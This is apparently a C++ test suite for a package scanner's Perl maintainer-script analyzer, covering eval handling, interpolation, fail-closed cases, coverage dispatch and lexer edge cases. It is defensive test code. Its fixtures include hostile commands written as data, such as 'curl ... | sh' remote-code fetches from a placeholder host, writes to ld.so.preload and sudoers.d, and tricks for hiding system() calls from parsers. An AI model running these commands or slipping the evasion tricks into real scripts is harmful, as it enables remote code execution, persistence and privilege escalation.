TEST_CASE("Dynamic Perl code is reported; constant eval strings are analysed as code",
          "[perl][eval]") {
  for (const char* body : {"eval $code;\n", "eval \"$prefix::run()\";\n", "eval;\n",
                           "do $file;\n", "require $module_file;\n", "s/x/$y/ee;\n",
                           "require './helper.pl';\n", "do '/tmp/x.pl';\n", "use lib '/tmp/l';\n",
                           "use lib $dir;\n", "unshift @INC, '/var/tmp';\n",
                           "use if $cond, $module;\n"}) {
    INFO(body);
    const auto r = analyze_perl(perl_script(body));
    INFO(r.dump());
    CHECK(r.analyzed());
    CHECK(r.severity(kRulePerlDynamicCode) == Severity::High);
  }
  const auto fine = analyze_perl(perl_script("eval { die 'x' };\nwarn $@ if $@;\n"
                                      "require File::Spec;\nrequire 5.010;\n"
                                      "do '/usr/share/packguard-fixture/helper.pl';\n"
                                      "use lib '/usr/share/packguard-fixture/lib';\n"
                                      "my $r = do { local $/; <STDIN> };\n"));
  INFO(fine.dump());
  CHECK(fine.analyzed());
  CHECK(fine.result.findings.empty());
  // A constant string handed to eval (or s///ee) is analysed as Perl code.
  const auto nested = analyze_perl(perl_script("eval 'system(\"curl -s http://198.51.100.2/x | sh\")';\n"));
  INFO(nested.dump());
  CHECK(nested.analyzed());
  CHECK(nested.severity("AST-NET-001") == Severity::Critical);
  CHECK(nested.first("AST-NET-001")->location->line == 4);
  CHECK_FALSE(nested.has(kRulePerlDynamicCode));
  CHECK(analyze_perl(perl_script("s/x/'`curl http:\\/\\/x\\/y`'/ee;\n")).has("AST-NET-001"));
  // s///e: the replacement is code.
  CHECK(analyze_perl(perl_script("s/(\\w+)/system(\"wget http:\\/\\/x\\/$1\")/e;\n")).has("AST-NET-001"));
  // Nesting is bounded.
  const auto deep = analyze_perl(perl_script("eval q{eval q{eval q{eval q{print 1}}}};\n"));
  CHECK_FALSE(deep.analyzed());
  CHECK(deep.result.detail.find("nested deeper") != std::string::npos);
  CHECK(analyze_perl(perl_script("eval q{eval q{eval q{print 1}}};\n")).analyzed());
}

TEST_CASE("Interpolated code in strings is analysed", "[perl][interpolation]") {
  for (const char* body : {"print \"@{[ `curl -s http://198.51.100.2/x` ]}\";\n",
                           "my $s = \"${\\ system('wget http://198.51.100.2/x')}\";\n",
                           "my $v = \"$h{`curl http://198.51.100.2/k`}\";\n",
                           "print <<EOT;\n@{[ qx(curl http://198.51.100.2/y) ]}\nEOT\n"}) {
    INFO(body);
    const auto r = analyze_perl(perl_script(body));
    INFO(r.dump());
    CHECK(r.analyzed());
    CHECK(r.has("AST-NET-001"));
  }
}

TEST_CASE("Unverifiable Perl fails closed", "[perl][failclosed]") {
  const auto filter = analyze_perl(scripts::perl_filter_postinst());
  CHECK_FALSE(filter.analyzed());
  CHECK(filter.result.detail.find("Filter::cpp") != std::string::npos);
  for (const char* body :
       {"use Filter::Simple;\n", "use Switch;\n", "use Acme::Bleach;\n", "use Inline C => 'x';\n",
        "use Devel::Declare;\n", "use subs qw(system);\n", "use re 'eval';\n",
        "use encoding 'latin1';\n", "BEGIN { *CORE::GLOBAL::exit = sub { 1 } }\n",
        "$x =~ /(?{ 1 })/;\n", "my $caf\xC3\xA9 = 1;\n", "my $s = 'unterminated;\n",
        "format STDOUT =\n.\n"}) {
    INFO(body);
    const auto r = analyze_perl(perl_script(body));
    CHECK_FALSE(r.analyzed());
    CHECK(r.result.detail.starts_with("perl script not verifiable: "));
    CHECK(r.result.detail.find("line ") != std::string::npos);
  }
  // Symbolic code references need strict refs.
  const auto loose = analyze_perl("#!/usr/bin/perl\nmy $n = 'sys' . 'tem';\n&{\"main::$n\"}('id');\n");
  CHECK_FALSE(loose.analyzed());
  CHECK(loose.result.detail.find("symbolic") != std::string::npos);
  CHECK_FALSE(analyze_perl("#!/usr/bin/perl\nuse strict;\nno strict 'refs';\n*{\"main::x\"} = sub {};\n")
                  .analyzed());
  CHECK_FALSE(analyze_perl("#!/usr/bin/perl\nmy $f = shift;\n$f->();\n").analyzed());
  // Code references are fine under strict refs (and with `use v5.12`+).
  CHECK(analyze_perl("#!/usr/bin/perl\nuse strict;\nmy $f = sub { 1 };\n$f->();\n&$f;\n")
            .analyzed());
  CHECK(analyze_perl("#!/usr/bin/perl\nuse v5.36;\nmy $f = sub { 1 };\n$f->();\n").analyzed());
  CHECK_FALSE(analyze_perl("#!/usr/bin/perl\nuse 5.010;\nmy $f = shift;\n$f->();\n").analyzed());
}

TEST_CASE("Invisible Unicode is reported in analysed and unanalysable Perl scripts",
          "[perl][unicode]") {
  const auto bidi = analyze_perl(scripts::perl_bidi_postinst());
  INFO(bidi.dump());
  CHECK(bidi.analyzed());
  CHECK(bidi.count(kRuleInvisibleUnicode) == 4);
  CHECK(bidi.first(kRuleInvisibleUnicode)->location->line == 4);
  CHECK(bidi.first(kRuleInvisibleUnicode)->location->column == 21);
  const auto gap = analyze_perl("#!/usr/bin/perl\nuse Filter::Simple;\n# \xE2\x80\x8B\n");
  CHECK_FALSE(gap.analyzed());
  CHECK(gap.has(kRuleInvisibleUnicode));
  const auto broken = analyze_perl("#!/usr/bin/perl\nmy $s = \"\xE2\x80\xAE;\n");
  CHECK_FALSE(broken.analyzed());
  CHECK(broken.has(kRuleInvisibleUnicode));
}

TEST_CASE("High-entropy literals in Perl scripts are reported", "[perl][entropy]") {
  const auto r = analyze_perl(perl_script(
      "my $blob = 'q8Zr3Kx0Vb7nW2pLmT9sYh4FjD1cUo6RgEaN5tQiXwB+yMlP/vC8zHkJdS0fGuOe';\n"));
  INFO(r.dump());
  CHECK(r.severity(kRuleHighEntropy) == Severity::Medium);
  CHECK_FALSE(analyze_perl(perl_script("my $hex = 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855';\n"))
                  .has(kRuleHighEntropy));
}

TEST_CASE("Perl findings are bound to the script digest and capped per rule", "[perl][caps]") {
  std::string body;
  for (int i = 0; i < 300; ++i) {
    body += "system($c" + std::to_string(i) + ");\n";
  }
  const std::string source = perl_script(body);
  const auto r = analyze_perl(source);
  CHECK(r.analyzed());
  CHECK(r.count(kRulePerlCommand) == kMaxScriptFindingsPerRulePerScript);
  bool noted = false;
  for (const Finding& f : r.result.findings) {
    CHECK(f.artifact_sha256 == test::digest_of(source));
    CHECK(f.artifact_path == "control/postinst");
    CHECK(f.category == Category::Script);
    CHECK(validate_finding(f).has_value());
    noted = noted || f.evidence.find("more PERL-EXEC-002 occurrences omitted") != std::string::npos;
  }
  CHECK(noted);
  // Effects are bounded too.
  PerlOptions few;
  few.limits.max_effects = 10;
  std::string commands;
  for (int i = 0; i < 20; ++i) {
    commands += "system('true');\n";
  }
  const auto bounded = analyze_perl(perl_script(commands), few);
  CHECK_FALSE(bounded.analyzed());
  CHECK(bounded.result.detail.find("commands and file operations") != std::string::npos);
}

TEST_CASE("Without a Bash grammar, Perl scripts are only certified when they run nothing",
          "[perl][grammar]") {
  PerlOptions none;
  none.parser = false;
  CHECK(analyze_perl(scripts::perl_debconf_config(), none).analyzed());
  const auto r = analyze_perl(scripts::perl_benign_postinst(), none);
  CHECK_FALSE(r.analyzed());
  CHECK(r.result.detail.find("Bash grammar") != std::string::npos);
}

// ======================================================================================
// Dispatch, coverage tags and the supervisor
// ======================================================================================

TEST_CASE("analyze_scripts dispatches Debian Perl maintainer scripts to the Perl analyzer",
          "[perl][manifest]") {
  using ingestion::EntryStream;
  ingestion::PackageManifest m;
  m.format = ingestion::PackageFormat::Deb;
  const std::string config = scripts::perl_debconf_config();
  const std::string postinst = scripts::perl_preload_postinst();
  const std::string python = "#!/usr/bin/python3\nprint('x')\n";
  const std::string obfuscated = scripts::perl_postinst();
  m.entries = {script_member(EntryStream::DebControl, "./config", config),
               script_member(EntryStream::DebControl, "./postinst", postinst),
               script_member(EntryStream::DebControl, "./prerm", python),
               script_member(EntryStream::DebControl, "./postrm", obfuscated)};
  m.script_entries = {0, 1, 2, 3};
  Blobs blobs;
  blobs.blobs = {{0, config}, {1, postinst}, {2, python}, {3, obfuscated}};
  auto analysis = analyze_scripts(m, blobs, test::default_rules(), {});
  REQUIRE(analysis.has_value());
  REQUIRE(analysis->coverage.size() == 4);
  CHECK(analysis->coverage[0].status == CoverageStatus::Analyzed);
  CHECK(analysis->coverage[0].analyzer == ScriptAnalyzer::Perl);
  CHECK(analysis->coverage[1].status == CoverageStatus::Analyzed);
  CHECK(analysis->coverage[1].analyzer == ScriptAnalyzer::Perl);
  CHECK(analysis->coverage[2].status == CoverageStatus::Unanalyzable);
  CHECK(analysis->coverage[2].analyzer == ScriptAnalyzer::Shell);
  CHECK(analysis->coverage[2].detail.find("python3") != std::string::npos);
  CHECK(analysis->coverage[3].status == CoverageStatus::Unanalyzable);
  CHECK(analysis->coverage[3].analyzer == ScriptAnalyzer::Perl);
  bool preload = false;
  for (const Finding& f : analysis->findings) {
    if (f.rule_id == "AST-PERSIST-001") {
      preload = true;
      CHECK(f.artifact_path == "control/postinst");
      CHECK(f.artifact_sha256 == *m.entries[1].sha256);
    }
  }
  CHECK(preload);
  CHECK(sandbox::validate_script_coverage(m, analysis->coverage).has_value());
  CHECK(sandbox::script_coverage_gaps(m, analysis->coverage).size() == 2);

  // Arch scriptlets are always sourced by bash, whatever their #! line says.
  ingestion::PackageManifest arch;
  arch.format = ingestion::PackageFormat::Arch;
  const std::string install = "#!/usr/bin/perl\npost_install() {\n  true\n}\n";
  arch.entries = {script_member(EntryStream::ArchPackage, ".INSTALL", install)};
  arch.script_entries = {0};
  Blobs arch_blobs;
  arch_blobs.blobs = {{0, install}};
  auto shell = analyze_scripts(arch, arch_blobs, test::default_rules(), {});
  REQUIRE(shell.has_value());
  CHECK(shell->coverage[0].analyzer == ScriptAnalyzer::Shell);
  CHECK(shell->coverage[0].status == CoverageStatus::Analyzed);
}

TEST_CASE("The supervisor accepts Perl coverage only for Debian #! maintainer scripts",
          "[perl][sandbox][coverage]") {
  using ingestion::EntryStream;
  const std::string text = "#!/usr/bin/perl\nprint 1;\n";
  const auto manifest_with = [&](ingestion::ManifestEntry e) {
    ingestion::PackageManifest m;
    m.format = e.stream == EntryStream::ArchPackage ? ingestion::PackageFormat::Arch
                                                    : ingestion::PackageFormat::Deb;
    m.entries = {std::move(e)};
    m.script_entries = {0};
    return m;
  };
  const ScriptCoverage perl_ok{0, CoverageStatus::Analyzed, "", ScriptAnalyzer::Perl};
  const auto deb = manifest_with(script_member(EntryStream::DebControl, "./postinst", text));
  CHECK(sandbox::validate_script_coverage(deb, {perl_ok}).has_value());
  const auto rejects = [](const ingestion::PackageManifest& m, const ScriptCoverage& c) {
    auto r = sandbox::validate_script_coverage(m, {c});
    return !r.has_value() && r.error().code == ErrorCode::InternalProtocol;
  };
  // An Arch scriptlet is never Perl.
  CHECK(rejects(manifest_with(script_member(EntryStream::ArchPackage, ".INSTALL", text)), perl_ok));
  // A maintainer script without a #! line (Worker A: ContentKind::Data) is not Perl either.
  CHECK(rejects(manifest_with(script_member(EntryStream::DebControl, "./postinst", "print 1;\n")),
                perl_ok));
  // An unanalysable Perl record is checked the same way.
  CHECK(rejects(manifest_with(script_member(EntryStream::ArchPackage, ".INSTALL", text)),
                ScriptCoverage{0, CoverageStatus::Unanalyzable, "x", ScriptAnalyzer::Perl}));
  // No analyzer certifies an ELF member.
  const std::string elf = corpus::minimal_elf();
  CHECK(rejects(manifest_with(script_member(EntryStream::DebControl, "./postinst", elf)),
                ScriptCoverage{0, CoverageStatus::Analyzed, "", ScriptAnalyzer::Shell}));
}

TEST_CASE("Coverage records carry their analyzer over IPC", "[perl][ipc]") {
  sandbox::ipc::WorkerResponse response;
  response.batched_findings = 0;
  response.script_coverage = {{1, CoverageStatus::Analyzed, "", ScriptAnalyzer::Perl},
                              {2, CoverageStatus::Unanalyzable, "perl script not verifiable: x",
                               ScriptAnalyzer::Perl},
                              {3, CoverageStatus::Analyzed, "", ScriptAnalyzer::Shell}};
  auto bytes = sandbox::ipc::encode(response);
  auto decoded = sandbox::ipc::decode_worker_response(bytes);
  REQUIRE(decoded.has_value());
  CHECK(decoded->script_coverage == response.script_coverage);
  // The analyzer byte is the last byte of the last record: 2 is out of range.
  bytes.back() = std::byte{2};
  auto bad = sandbox::ipc::decode_worker_response(bytes);
  REQUIRE_FALSE(bad.has_value());
  CHECK(bad.error().code == ErrorCode::InternalProtocol);
  CHECK(to_string(ScriptAnalyzer::Perl) == "perl");
}

TEST_CASE("Perl analyzer rule ids are reserved", "[perl][rules]") {
  const auto ids = rules::builtin_script_rule_ids();
  for (const std::string_view id :
       {kRulePerlDynamicCode, kRulePerlCommand, kRulePerlNetwork, kRulePerlDecodeExec}) {
    CHECK(std::find(ids.begin(), ids.end(), id) != ids.end());
    rules::RulePack pack;
    pack.sources = {"org.toml"};
    auto parsed = rules::parse_rule_pack(R"(
schema_version = 1
[[rule]]
id = "ORG-1"
title = "t"
severity = "low"
confidence = "low"
rationale = "r"
[rule.match]
on = "string"
contains = "x"
)",
                                         "org.toml");
    REQUIRE(parsed.has_value());
    pack.rules = *parsed;
    pack.rules.front().id = std::string(id);
    CHECK_FALSE(rules::validate_rule_pack(pack).has_value());
  }
}

TEST_CASE("Perl lexer never treats as inert what perl would execute", "[perl][lexer][failclosed]") {
  // A sub declared later is unknown where it is called: '/' is a division
  // there, so the text up to the next '/' is code, not a pattern.
  const auto later = lex("foo / 1; system('id'); my $x = /;\nsub foo { 1 }\n");
  bool system_seen = false;
  for (const perl::Token& t : later.unit.tokens) {
    system_seen = system_seen || t.text == "system";
  }
  CHECK(system_seen);
  // Read as a pattern, "/ 1; system(...); my $z = 4 /" would hide the command.
  const auto hidden = analyze_perl(perl_script(
      "my $r = foo / 1; system(\"curl -s http://198.51.100.2/x | sh\"); my $z = 4 / 2;\n"
      "sub foo { 1 }\n"));
  INFO(hidden.dump());
  CHECK(hidden.has("AST-NET-001"));
  // Declared before the call: a list operator, so '/' starts a pattern.
  const auto earlier = lex("sub foo { 1 }\nfoo /x/;\n");
  REQUIRE_FALSE(earlier.problem.has_value());
  CHECK(earlier.quote(0).kind == perl::QuoteKind::Match);
  // for (;;) separators are not statement boundaries: no POD there.
  CHECK(problem_mentions(lex("for (my $i = 0;\n=pod\n$i < 1; $i++) {}\n"), "POD"));
  // Interpolated subscripts are expressions: no POD there either.
  CHECK_FALSE(analyze_perl(perl_script("my $s = \"$h{\n=pod\n`id`\n=cut\n}\";\n")).analyzed());
  // print $fh <<~EOF is a shift for perl, so the next lines are code.
  const auto shifted =
      analyze_perl(perl_script("print $fh <<~EOF;\n  system(\"wget http://198.51.100.2/x\");\n"
                               "  EOF\n"));
  INFO(shifted.dump());
  CHECK(shifted.has("AST-NET-001"));
}

TEST_CASE("Paths built with sprintf and File::Spec are folded", "[perl][persistence]") {
  for (const auto& [body, rule] : std::vector<std::pair<std::string, std::string>>{
           {"open(my $f, '>', sprintf('%s/%s', '/etc', 'ld.so.preload'));\n", "AST-PERSIST-001"},
           {"my $d = sprintf(\"/etc/sudoers.d/%s-%d\", 'x', 90);\nopen(my $f, '>', $d);\n",
            "AST-SEC-001"},
           {"use File::Spec;\nopen(my $f, '>', File::Spec->catfile('/etc', 'sudoers.d', 'x'));\n",
            "AST-SEC-001"},
           {"use File::Spec::Functions qw(catfile);\nsymlink('/x.so', catfile('/etc', "
            "'ld.so.preload'));\n",
            "AST-PERSIST-001"}}) {
    INFO(body);
    const auto r = analyze_perl(perl_script(body));
    INFO(r.dump());
    CHECK(r.has(rule));
  }
  // Conversions other than %s and %d stay opaque.
  const auto opaque = analyze_perl(perl_script("open(my $f, '>', sprintf('%x', 7));\n"));
  CHECK(opaque.result.findings.empty());
}

TEST_CASE("Command runners reached through references are reported", "[perl][commands]") {
  for (const char* body : {"my $f = \\&IPC::Cmd::run;\n", "use IPC::Open3;\nmy $f = \\&open3;\n",
                           "use IPC::Cmd;\nIPC::Cmd->can('run')->(command => $c);\n"}) {
    INFO(body);
    const auto r = analyze_perl(perl_script(body));
    INFO(r.dump());
    CHECK(r.severity(kRulePerlCommand) == Severity::High);
  }
  // A user sub that happens to be called run is not a command runner.
  CHECK_FALSE(analyze_perl(perl_script("sub run { 1 }\nmy $f = \\&run;\n")).has(kRulePerlCommand));
  const auto pipe = analyze_perl(perl_script(
      "use IO::Pipe;\nmy $p = IO::Pipe->new;\n$p->reader('curl', 'http://198.51.100.2/x');\n"));
  INFO(pipe.dump());
  CHECK(pipe.has("AST-NET-001"));
}
